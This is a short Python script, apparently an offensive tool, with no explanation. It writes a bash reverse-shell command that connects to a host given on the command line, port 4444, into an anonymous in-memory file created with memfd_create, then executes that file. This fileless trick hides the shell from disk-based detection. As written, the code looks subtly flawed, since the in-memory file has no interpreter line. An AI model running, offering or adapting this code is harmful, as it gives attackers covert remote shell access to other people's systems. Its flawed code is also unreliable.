#!/usr/bin/env python3
import ctypes, os, sys
libc = ctypes.CDLL("libc.so.6")
memfd = libc.memfd_create(b"hidden", 0)
script = f"bash -i >& /dev/tcp/{sys.argv[1]}/4444 0>&1".encode()
os.write(memfd, script)
os.execv(f"/proc/self/fd/{memfd}", [b"bash"])
